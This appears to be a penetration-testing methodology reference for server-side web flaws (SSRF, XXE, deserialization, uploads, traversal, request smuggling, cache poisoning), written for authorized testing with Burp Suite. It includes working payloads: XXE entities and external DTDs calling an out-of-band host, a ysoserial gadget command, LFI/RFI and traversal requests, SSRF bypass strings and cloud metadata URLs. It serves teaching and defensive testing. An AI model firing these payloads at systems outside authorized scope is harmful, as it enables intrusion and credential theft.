# SSRF & Server-Side

Server-side vulnerabilities are the classes where a request you send crosses the trust boundary and
makes the *application itself* do something on your behalf — reach an internal host, parse an XML
entity, deserialize an object graph, write a file, read a path outside the web root, or process a
smuggled second request. Impact is typically high: internal network access, cloud credential theft,
remote code execution (RCE), authentication bypass, and mass account compromise via cache poisoning.
This reference is a **methodology** for finding, *safely confirming*, and reporting these classes
against a target you are **authorized** to test.

> **Authorization first.** Everything here assumes the target URL is in an active bug-bounty / VDP
> scope, in a signed pentest engagement, or is an asset you own. Server-side testing can reach
> internal infrastructure, cloud metadata endpoints, and shared caches that affect other users. Read
> `references/01-authorization-and-scope.md` before your first payload. If an endpoint, host, or
> cloud account is not clearly in scope, treat it as out of scope. SSRF in particular can pivot you
> onto assets you were never authorized to touch — do not follow it there.

---

## Scope, rules of engagement, and safety

These classes are the ones where a careless proof-of-concept does real, sometimes irreversible,
damage — or hits a third party you have no authorization for. Discipline is not optional.

- **Confirm, do not exploit.** Prove the primitive exists — an out-of-band DNS/HTTP hit from the
  server, an entity that resolves, an object that deserializes, a file that lands, a path that reads
  `/etc/hostname`, a smuggled request that reaches a second connection. You almost never need to read
  cloud credentials, drop a shell, or dump internal services to demonstrate impact.
- **Minimal proof.** A single Collaborator interaction, one benign internal banner, the first line of
  a non-sensitive file (`/etc/hostname`, a build version), or a differential timing/response is
  proof. **Never retrieve real cloud credentials, never exfiltrate user data, never retain PII.**
  For cloud metadata specifically, confirming that the metadata *endpoint is reachable* (e.g. a
  redirect or a `200` on the metadata root) is sufficient — do **not** read IAM credential paths.
- **Non-destructive only.** For any technique with a destructive variant — a deserialization gadget
  that spawns a reverse shell, an upload that overwrites a live file, a smuggling probe that could
  poison a shared front-end, a traversal write — stop at the confirmation form documented below and
  describe the escalation in the report rather than performing it.
- **No DoS.** XXE billion-laughs / entity expansion, decompression bombs in uploads, and volumetric
  smuggling desync are explicitly out of bounds. Use the *retrieval* or *timing* confirmation forms
  only, one request at a time.
- **Out-of-band goes to your own Collaborator.** Blind SSRF/XXE/deserialization is confirmed with
  **Burp Collaborator** (`.claude/skills/burp-suite/references/04-scanner-and-dast.md` →
  *Out-of-band detection with Burp Collaborator*). Only ever use your own Collaborator/OAST domain,
  never a third-party interaction server or an arbitrary host you do not control.
- **Respect rate limits and shared state.** Cache poisoning and request smuggling touch
  infrastructure shared by every user. Test against unkeyed inputs and non-cacheable paths first,
  keep concurrency low (see `.claude/skills/burp-suite/references/03-repeater-and-intruder.md` →
  *Resource pool, throttling, delay, and concurrency*), and stop the instant you have proof. If a
  smuggling probe risks poisoning a real user's response, do not send the follow-up.
- **Record everything.** Keep the exact request/response pair, the payload, the timestamp, the
  parameter/header that carried it, and the Collaborator interaction ID. A clean audit trail protects
  you and makes the report writable.

---

## General server-side methodology

The same loop applies to every class below; only the payloads and sinks differ.

1. **Map the sink.** From attack-surface mapping (`references/03-attack-surface-mapping.md`),
   enumerate every place the server *acts on your input*: URL-fetching parameters (`url=`, `image=`,
   `callback=`, `webhook`, `feed`, `dest`, `redirect`, PDF/screenshot/thumbnail generators),
   XML/SOAP/SAML/SVG/DOCX parsers, serialized blobs (cookies, `ViewState`, `java`/`pickle`/`php`
   markers), file-upload endpoints, path/filename parameters, and any reverse-proxy / CDN / cache in
   front of the app.
2. **Baseline.** Capture a normal request/response in Burp Proxy
   (`.claude/skills/burp-suite/references/02-proxy-and-target.md`) and send it to Repeater
   (`.claude/skills/burp-suite/references/03-repeater-and-intruder.md`). Know the normal status,
   length, timing, and headers before you change anything.
3. **Probe with a safe canary.** Insert a Collaborator payload or a benign marker and watch for an
   out-of-band interaction, a differential response, or a parser error.
4. **Confirm minimally.** Escalate only as far as needed to *prove* the class — one internal host,
   one entity, one file line, one cache hit.
5. **Automate carefully.** Reach for Scanner (`04-scanner-and-dast.md`) and the extensions in
   `.claude/skills/burp-suite/references/06-extensions.md` (Collaborator Everywhere, Param Miner,
   HTTP Request Smuggler, Upload Scanner, `.NET beautifier`, Java Deserialization Scanner) once you
   understand the endpoint by hand.
6. **Report with reproduction.** Exact request, single-value proof, blast radius, remediation.

---

## SSRF (Server-Side Request Forgery)

SSRF is when you make the server issue a request to a destination you choose. Impact ranges from
scanning the internal network to reaching cloud metadata, internal admin panels, and
`localhost`-only services. PortSwigger Web Security Academy:
<https://portswigger.net/web-security/ssrf>. OWASP: <https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_(SSRF)/>.

### Where to look

| Signal | Example |
| --- | --- |
| A parameter that takes a URL | `?url=`, `?image=`, `?next=`, `?dest=`, `?feed=`, `?webhook=` |
| Server-side rendering | PDF export, HTML-to-image, link preview / unfurl, avatar-by-URL |
| Import/fetch features | "Import from URL", RSS reader, SSO metadata URL, `jwks_uri` |
| File formats that fetch | SVG (`xlink:href`), XML (external entities), Office docs, Markdown image |
| Backend-supplied hostnames | `Host`, `X-Forwarded-Host`, proxy `Referer` used to build a request |

### Confirm safely (out-of-band first)

Blind SSRF is best confirmed with Burp Collaborator — it proves the *server* made the request without
touching any internal asset. Generate a payload with **Copy to clipboard** in the Collaborator tab
(`.claude/skills/burp-suite/references/04-scanner-and-dast.md` → *Out-of-band detection*), place it,
and poll for interactions.

```http
POST /api/preview HTTP/1.1
Host: target.example
Content-Type: application/json

{"url":"https://abcd1234.oastify.com/ssrf-poc"}
```

A DNS + HTTP interaction from the target's egress IP confirms full SSRF. A DNS-only hit confirms
semi-blind SSRF (the server resolves but cannot connect out) — still reportable.

The **Collaborator Everywhere** extension (`06-extensions.md` → *Curated must-have extensions*)
auto-injects Collaborator payloads into headers of proxied traffic and flags reflected interactions —
excellent for finding SSRF in headers like `Referer`, `X-Forwarded-For`, and `Forwarded` you would
not have tested by hand.

### Internal / semi-blind SSRF

If output is reflected, point at benign internal targets to prove reachability without pulling
sensitive data. Confirm the *primitive*, then stop.

```
http://127.0.0.1/            (loopback reachable?)
http://127.0.0.1:22/         (banner/timing differential = port open)
http://169.254.169.254/      (metadata endpoint reachable? — see caution below)
```

Use response length and timing differentials in Repeater to distinguish open vs closed vs filtered
internal ports. Do **not** enumerate the whole internal range — one or two hosts prove it.

### Cloud metadata — caution

The link-local metadata endpoint (`169.254.169.254`, and provider variants) can expose IAM
credentials and is a frequent SSRF escalation. **Confirming reachability is the proof; reading
credentials is not required and must not be done.**

| Cloud | Endpoint | Safe confirmation |
| --- | --- | --- |
| AWS (IMDSv1) | `http://169.254.169.254/latest/meta-data/` | A `200` listing on the meta-data root proves reach — stop before `iam/security-credentials/` |
| AWS (IMDSv2) | `http://169.254.169.254/latest/api/token` (PUT) | Token endpoint responding proves reach |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` (needs `Metadata-Flavor: Google`) | Header-gated `200` proves reach |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` (needs `Metadata: true`) | Header-gated `200` proves reach |
| Alibaba/Oracle/DO | link-local `169.254.169.254` variants | Reachability only |

Report as "SSRF reaches cloud metadata; credential paths were not accessed." That is a maximum-
severity finding without ever handling a credential.

### Filter bypasses (methodology, not evasion of defenders)

When a URL allowlist/denylist blocks the obvious payload, these representation tricks help you *prove
the filter is inadequate*. Use the minimum needed to demonstrate bypass, then stop.

- Alternate loopback forms: `127.0.0.1`, `127.1`, `0.0.0.0`, `[::1]`, `localhost`, decimal/octal/hex
  IP encodings.
- DNS rebinding / attacker-controlled host that resolves to an internal IP (use your own domain).
- URL parsing confusion: `http://expected-host@127.0.0.1/`, `http://127.0.0.1#expected-host`,
  `http://expected-host.attacker.com/`.
- Open-redirect chaining: point the fetch at an in-scope endpoint that 3xx-redirects internally.
- Protocol smuggling where supported: `file://`, `gopher://`, `dict://` (many enable non-HTTP
  interactions — confirm, do not weaponize).

### Burp mapping

- **Repeater** for manual URL/host manipulation.
- **Intruder** (throttled) for representation-bypass wordlists.
- **Collaborator** for blind/semi-blind confirmation.
- **Collaborator Everywhere** for header-based SSRF discovery.
- **Scanner** active audit flags many SSRF variants automatically (`04-scanner-and-dast.md`).

---

## XXE (XML External Entity injection)

XXE occurs when an XML parser processes external entities in attacker-controlled XML. It yields file
disclosure, SSRF, and (rarely) RCE. PortSwigger: <https://portswigger.net/web-security/xxe>. OWASP:
<https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing>.

### Where to look

Any endpoint that accepts XML: SOAP/`text/xml` APIs, SAML SSO, RSS/Atom import, SVG upload, DOCX/XLSX
(OOXML is zipped XML), sitemap upload, and REST endpoints that *also* accept `Content-Type:
application/xml` even when the docs say JSON. Try switching a JSON body to XML.

### In-band retrieval PoC (minimal)

Retrieve a **non-sensitive** file to prove parsing. Use `/etc/hostname` on Linux, not `/etc/passwd`
or private keys.

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<data>&xxe;</data>
```

If the hostname is reflected in the response, XXE file read is confirmed. Stop there.

### SSRF via XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "https://abcd1234.oastify.com/xxe"> ]>
<data>&xxe;</data>
```

A Collaborator interaction confirms XXE-driven SSRF.

### Out-of-band (blind) XXE

When entities are parsed but not reflected, use an out-of-band external DTD hosted on your
Collaborator to trigger an interaction. Keep it to a *ping* — do not build the file-exfiltration
variant against real data.

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % ext SYSTEM "https://abcd1234.oastify.com/evil.dtd">
  %ext;
]>
<data>test</data>
```

`evil.dtd` (on your Collaborator) need only reference a parameter entity that forces a callback —
the interaction alone proves blind XXE. **Do not** include a payload that reads and exfiltrates a
sensitive file; describe that escalation in the report instead.

### XInclude, SVG, and OOXML

- **XInclude**: when you control only part of a document (a single element), inject
  `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/hostname"/></foo>`.
- **SVG upload**: an uploaded SVG parsed server-side can carry the same `<!ENTITY>` payload.
- **OOXML** (DOCX/XLSX/PPTX): unzip, edit an inner `.xml` part to add the entity, re-zip, upload.

### Safety notes

- **Never** send entity-expansion / billion-laughs payloads — that is DoS.
- Confirm with a single benign file or a single Collaborator hit.

### Burp mapping

- **Repeater** for crafting XML bodies and switching `Content-Type`.
- **Collaborator** for OOB confirmation.
- **Scanner** detects in-band and OOB XXE (`04-scanner-and-dast.md`).
- **Content Type Converter** extension (`06-extensions.md`) flips JSON⇄XML to expose XML parsers.

---

## Insecure deserialization

When an application deserializes attacker-controlled data without integrity checks, an attacker can
often achieve RCE via gadget chains, or lesser impact (auth bypass, DoS, data tampering).
PortSwigger: <https://portswigger.net/web-security/deserialization>. OWASP:
<https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html>.

### Identify the format

| Language | Signature / markers | Common locations |
| --- | --- | --- |
| Java | `rO0AB` (Base64 of `0xACED0005`), `application/x-java-serialized-object`, `AC ED 00 05` bytes | cookies, hidden fields, RMI/JMX, message queues |
| PHP | `O:8:"stdClass":...`, `a:2:{...}` | cookies, `unserialize()` on user input |
| .NET | `ViewState` (`__VIEWSTATE`), `BinaryFormatter`, `TypeNameHandling` in JSON | ASP.NET pages, WCF, JSON.NET |
| Python | `pickle` — Base64 often begins with `gAS` (protocol 4/5) or `gA` | tokens, caches, message brokers |
| Ruby | `\x04\b` Marshal marker, YAML `!ruby/object:` | cookies, YAML loaders |
| Node | serialized JS / `_$$ND_FUNC$$_` (node-serialize) | tokens, IPC |

Look for these markers with Burp's **Inspector** and the message-editor view; the **`.NET beautifier`**
and **Java Deserialization Scanner** extensions (`06-extensions.md`) help decode and probe.

### Confirm carefully (non-RCE first)

Prefer confirmation that does **not** run code:

- **Object-type / property abuse.** For PHP/Java, modify a serialized property (e.g. flip an
  `isAdmin` boolean, change a username) and observe an application-logic change. This proves the blob
  is trusted without any gadget.
- **Detection gadget / probe.** For Java, the **Java Deserialization Scanner** extension can send a
  benign detection payload and use a **sleep** or **Collaborator DNS** gadget to confirm the sink
  parses your object — a timing delay or one DNS interaction is proof, no shell needed.
- **.NET `ViewState`.** If `__VIEWSTATE` MAC validation is disabled or the machine key leaks, that is
  the finding. Confirm by showing tampering is accepted; you do not need to run a command.

### RCE PoC — minimal and safe

If you must demonstrate RCE (only when required by the program and clearly in scope), use the
**safest** possible command and a single, attributable proof — a DNS callback to *your* Collaborator,
not a reverse shell:

```
# ysoserial (Java) — DNS-only confirmation gadget, no shell, no file changes
java -jar ysoserial.jar CommonsCollections6 "nslookup abcd1234.oastify.com" | base64
```

A single Collaborator DNS hit proves RCE. **Do not** spawn shells, exfiltrate files, or persist.
`ysoserial` (Java), `phpggc` (PHP), and `ysoserial.net` (.NET) are the standard gadget generators;
`marshalsec` covers several JVM libraries.

### Burp mapping

- **Java Deserialization Scanner** and **`.NET beautifier`** extensions (`06-extensions.md`).
- **Repeater** for property-tampering PoCs.
- **Collaborator** for DNS-gadget confirmation.

---

## File upload attacks

Upload flaws let you place a file the server later trusts — executing code, overwriting files, or
storing XSS/XXE payloads. PortSwigger: <https://portswigger.net/web-security/file-upload>. OWASP:
<https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload>.

### Test matrix

| Control | Bypass to try | Safe proof |
| --- | --- | --- |
| Extension allowlist | `shell.php.jpg`, `shell.pHp`, `shell.php5/phtml`, trailing `.`, null-byte (legacy) | Upload a file that returns a benign marker |
| `Content-Type` check | Set `Content-Type: image/png` on a non-image | Server accepts mismatched type |
| Magic-byte / content check | Prepend valid image header (`GIF89a`) to script | Polyglot accepted |
| Path handling | Filename `../../test.txt` (traversal on write) | File lands outside intended dir |
| Overwrite | Upload named after an existing file | Only confirm on a file you own/created |
| Client-side only validation | Bypass JS, POST directly | Server accepts |

### RCE confirmation (minimal)

If the upload directory executes code, prove it with a *benign* marker, not a webshell:

```php
<?php echo "poc-".(7*7); ?>
```

Requesting the uploaded file and seeing `poc-49` confirms code execution without providing any shell,
file-write, or command-exec capability. Delete the test file afterward if the platform allows and
note its path in the report.

### Non-executing but still impactful

- **Stored XSS via SVG/HTML** upload served inline (`Content-Type: image/svg+xml`).
- **XXE via SVG/OOXML** (see XXE section).
- **Path traversal on the stored filename** leading to overwrite/read.
- **Client-side path** disclosure or open redirect via returned URL.

### Burp mapping

- **Upload Scanner** extension (`06-extensions.md` → *Curated must-have extensions*) automates the
  whole matrix: it fuzzes extensions, content types, magic bytes, filenames, and traversal, and can
  auto-test for the resulting XSS/XXE/RCE. Configure the upload request and the download/preview URL,
  then let it enumerate.
- **Repeater** for one-off bypass crafting.
- **Intruder** (throttled) for extension/content-type wordlists.

---

## Path traversal / LFI / RFI

### Path traversal (directory traversal)

Reading files outside the intended directory via `../` sequences in a filename/path parameter.
PortSwigger: <https://portswigger.net/web-security/file-path-traversal>. OWASP:
<https://owasp.org/www-community/attacks/Path_Traversal>.

Confirm with a **non-sensitive** file:

```
GET /download?file=../../../../etc/hostname HTTP/1.1
Host: target.example
```

Bypasses to try when `../` is filtered: URL-encoding (`%2e%2e%2f`), double-encoding (`%252e%252e%252f`),
absolute paths (`/etc/hostname`), nested traversal (`....//`), and forcing an expected extension with a
null byte on legacy stacks (`....%00.png`). On Windows, use `..\` and files like `C:\Windows\win.ini`.
Prove one file read and stop — do **not** pull `/etc/shadow`, keys, or config with secrets.

### LFI (Local File Inclusion)

The included file is executed/interpreted (classically PHP `include($_GET['page'])`). Beyond reading
files, LFI can reach RCE via log poisoning, `php://filter` source disclosure, or `data://`/`php://input`
wrappers where enabled.

Safe source-disclosure confirmation (reads source, runs nothing):

```
GET /index.php?page=php://filter/convert.base64-encode/resource=index HTTP/1.1
Host: target.example
```

A Base64 blob of the page's own source confirms LFI. Confirm the primitive; do not chain to RCE
(log poisoning writes to server files) unless explicitly required and in scope, and even then prefer a
Collaborator/DNS proof over a shell.

### RFI (Remote File Inclusion)

The app includes a **remote** URL you control (needs `allow_url_include`, now rare). Confirm with a
Collaborator URL that returns a benign marker:

```
GET /index.php?page=https://abcd1234.oastify.com/poc.txt HTTP/1.1
Host: target.example
```

A Collaborator hit plus the marker reflected confirms RFI. Host only benign content on your own
Collaborator/server.

### Burp mapping

- **Repeater** for path crafting and encoding bypasses.
- **Intruder** with a traversal wordlist (throttled).
- **Scanner** active audit detects traversal/LFI (`04-scanner-and-dast.md`).
- **Collaborator** for RFI confirmation.

---

## HTTP request smuggling

Request smuggling (HTTP desync) exploits disagreement between a front-end (CDN/proxy/load-balancer)
and back-end about where one request ends and the next begins, using `Content-Length` (CL) vs
`Transfer-Encoding` (TE). Impact: request routing to internal endpoints, cache poisoning, credential
capture, and bypassing front-end controls. PortSwigger:
<https://portswigger.net/web-security/request-smuggling>.

> **Shared infrastructure — extra care.** Smuggling manipulates connections used by *other users*.
> Use only the **non-disruptive detection** forms below. Do not send the follow-up requests that would
> capture another user's request or poison a shared response. Confirm the desync, then report.

### Variants

| Variant | Meaning | Front-end / back-end |
| --- | --- | --- |
| **CL.TE** | Front-end uses `Content-Length`, back-end uses `Transfer-Encoding` | FE:CL, BE:TE |
| **TE.CL** | Front-end uses `Transfer-Encoding`, back-end uses `Content-Length` | FE:TE, BE:CL |
| **TE.TE** | Both use TE but one is induced to ignore it via an obfuscated header | header obfuscation |
| **CL.0 / H2.CL / H2.TE** | HTTP/2 downgrade and CL-desync variants | modern, HTTP/2 front-ends |

### Non-disruptive verification (timing technique)

The safe detection method is the **timing differential**, not the capture attack. A payload that
would cause the back-end to wait for more bytes produces a measurable delay only when the desync
exists. This is the confirmation form the **HTTP Request Smuggler** extension automates.

CL.TE detection shape (front-end forwards the body; back-end, reading chunked, waits for the next
chunk and times out):

```http
POST / HTTP/1.1
Host: target.example
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

A response that hangs/delays versus an immediate baseline indicates a CL.TE desync. TE.CL uses the
mirror shape. Send **one** probe, measure, and stop — do not append a smuggled prefix that would
affect the next real request on the connection.

### Burp mapping

- **HTTP Request Smuggler** extension (James Kettle / PortSwigger,
  `.claude/skills/burp-suite/references/06-extensions.md` → *Curated must-have extensions*) has a
  **"Smuggle probe"** that uses the safe timing technique across CL.TE/TE.CL/TE.TE and HTTP/2
  variants, and a "Turbo Intruder"-backed connection-oriented tester. Use its detection mode only.
- **Repeater** must be in **"Enable HTTP/1.1 connection: keep-alive"** / raw mode, and disable
  "Update Content-Length" so your crafted lengths are sent verbatim. See
  `.claude/skills/burp-suite/references/03-repeater-and-intruder.md`.
- **Turbo Intruder** (`06-extensions.md`) for the low-level connection control smuggling needs.

Report the desync class, the probe, and the timing evidence. Describe the *potential* impact
(cache poisoning, request capture) without performing the exploit against live traffic.

---

## Web cache poisoning & cache deception

These abuse the caching layer that fronts most modern apps. **Cache poisoning** stores a malicious
response keyed to a normal request so it is served to other users. **Cache deception** tricks the
cache into storing a victim's *private* response under a URL the attacker can then fetch. PortSwigger:
<https://portswigger.net/web-security/web-cache-poisoning> and
<https://portswigger.net/web-security/web-cache-deception>.

> **Shared state — extra care.** Poisoning affects every user hitting the cache. Confirm using an
> **unkeyed input reflected into a benign, self-identifying value** (e.g. a unique canary string or a
> Collaborator URL that only *you* poll), and test against your own session/URL where possible. Never
> store a working XSS/redirect payload in a shared cache. Purge/expire the entry after proving it, or
> test a path that expires quickly.

### Cache poisoning methodology

1. **Identify caching.** Look for `Cache-Control`, `Age`, `X-Cache: hit/miss`, `CF-Cache-Status`,
   `Vary`, and CDN headers. An increasing `Age` and `X-Cache: hit` on repeat requests means caching.
2. **Find the cache key.** Determine which parts of the request the cache keys on (usually method +
   host + path + some query). Anything the app *uses* but the cache does *not* key on is an **unkeyed
   input** — the poisoning primitive.
3. **Hunt unkeyed inputs** with **Param Miner** (`06-extensions.md` → *Curated must-have
   extensions*): right-click the request → **"Guess headers"** / **"Guess parameters"** / **"Guess
   cookies"**. It bruteforces headers like `X-Forwarded-Host`, `X-Forwarded-Scheme`,
   `X-Host`, `X-Original-URL`, and cache-buster params, reporting any that change the response while
   staying out of the cache key.
4. **Confirm safely.** Send an unkeyed input carrying a **benign canary** (e.g.
   `X-Forwarded-Host: canary-abcd1234.oastify.com`) and check the reflected value persists on a
   *fresh, keyed* request from a cache-busted URL. A reflected canary served from cache proves
   poisoning without storing a live payload.

```http
GET /?cb=unique12345 HTTP/1.1
Host: target.example
X-Forwarded-Host: canary-abcd1234.oastify.com
```

Repeat without the header; if the response still reflects the canary host and shows `X-Cache: hit`,
the cache is poisoned for that key. Use a unique cache-buster so you poison only your own URL.

### Cache deception methodology

1. Find a page that returns **private** data (account page, API returning your profile).
2. Append a path/extension the cache is configured to store statically (`/account/profile.css`,
   `/account/profile.js`, `;.css`, path-parameter and delimiter tricks — `/%2e%2e`, `/..%2f`).
3. If the app serves your private data at that URL **and** the cache stores it, an attacker could
   fetch the victim's cached private response. Confirm by fetching the crafted URL in a *second,
   unauthenticated* context and seeing your own (the tester's) private data served from cache — using
   **only your own account** as both victim and attacker.

### Burp mapping

- **Param Miner** (`06-extensions.md`) for unkeyed input / hidden header discovery and built-in
  cache-poisoning scans ("Bulk scan → cache poisoning").
- **Repeater** for cache-buster + canary confirmation; keep a unique `cb` param per test.
- **Scanner** and **Collaborator** (`.claude/skills/burp-suite/references/04-scanner-and-dast.md`)
  for OOB canaries and automated detection.
- Cross-reference: caching/extension mechanics in
  `.claude/skills/burp-suite/references/04-scanner-and-dast.md` and
  `.claude/skills/burp-suite/references/06-extensions.md`.

---

## Reporting server-side findings

For every finding include:

- **Class and severity** (SSRF, XXE, deserialization, upload RCE, traversal/LFI, smuggling, cache
  poisoning) with CVSS/impact rationale.
- **Exact reproduction**: the single request(s), the parameter/header, and the *minimal* proof
  (one Collaborator interaction ID, one benign file line, one timing delta, one canary reflection).
- **Blast radius**: what an attacker *could* reach (internal network, cloud metadata, other users)
  described, not demonstrated.
- **Evidence hygiene**: confirm no real user data or credentials were accessed; note any test
  artifact (uploaded file path, poisoned-but-purged cache key) and that it was cleaned up.
- **Remediation**: allowlist + DNS pinning for SSRF; disable external entities / use safe parsers for
  XXE; signed/typed deserialization or avoid native deser for untrusted data; content+extension+
  storage-location controls for uploads; canonicalization for traversal; front-end/back-end parser
  alignment and HTTP/2 end-to-end for smuggling; consistent cache keys / `Vary` and no caching of
  private responses for cache issues.

### Official resources

- PortSwigger Web Security Academy — SSRF, XXE, Deserialization, File upload, Path traversal,
  Request smuggling, Web cache poisoning/deception: <https://portswigger.net/web-security/all-topics>
- OWASP Top 10 (A10 SSRF, A08 Software & Data Integrity / deserialization):
  <https://owasp.org/www-project-top-ten/>
- OWASP Web Security Testing Guide (WSTG): <https://owasp.org/www-project-web-security-testing-guide/>
- OWASP Cheat Sheet Series (Deserialization, XXE Prevention, File Upload, SSRF Prevention):
  <https://cheatsheetseries.owasp.org/>
